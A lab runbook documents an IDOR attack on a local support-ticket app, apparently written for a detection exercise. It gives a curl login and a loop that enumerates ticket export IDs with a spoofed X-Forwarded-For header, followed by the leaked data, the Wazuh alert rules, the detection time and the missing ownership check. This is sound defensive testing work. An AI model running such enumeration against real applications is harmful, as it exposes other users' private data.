# Runbook -- IDOR (ticket export)

## Tools used
- curl (sending HTTP requests with the session cookie)

## Commands executed
```
./attacks/scripts/idor.sh
```
```
curl -s -c cookies.txt -X POST http://127.0.0.1:3000/login \
     -d "email=jdupont@supportdesk.local&password=User_123" -o /dev/null

for id in $(seq 1 42)
do
     curl -s -b cookies.txt \
          -H "X-Forwarded-For: 203.0.113.42" \
          "http://127.0.0.1:3000/tickets/$id/export"
done
```

## Observations
- Logged in as a regular user (jdupont), not an admin.
- All 42 tickets exported, including tickets owned by other users.
- Each request returned 200 OK -- nothing looks abnormal from the status code.
- Sensitive internal information leaked (server room / badge access,
  password resets, VPN/MFA, guest Wi-Fi password).
- The application stayed available during the attack.

## Wazuh alerts
| Rule | Level | Count | Description |
|-------|--------|--------|-------------|
| 100103 | 3 | <to measure> | Ticket export access |
| 100104 | 10 | <to measure> | Probable IDOR enumeration (10 exports / 20 s, same IP) |

## Detection time
~2 seconds (threshold of 10 exports in 20 s reached quickly).

## Exploited weakness
The /tickets/:id/export route only checks that the user is authenticated
(isAuthenticated), never that the ticket belongs to them. Any logged-in
user can read any ticket by changing the id in the URL.
Hard to detect with a status-based rule (all responses are 200 OK):
detection relies on the enumeration behavior (volume from the same IP).
A stronger detection would require logging the ticket owner alongside the
requester, then comparing the two in the same event.
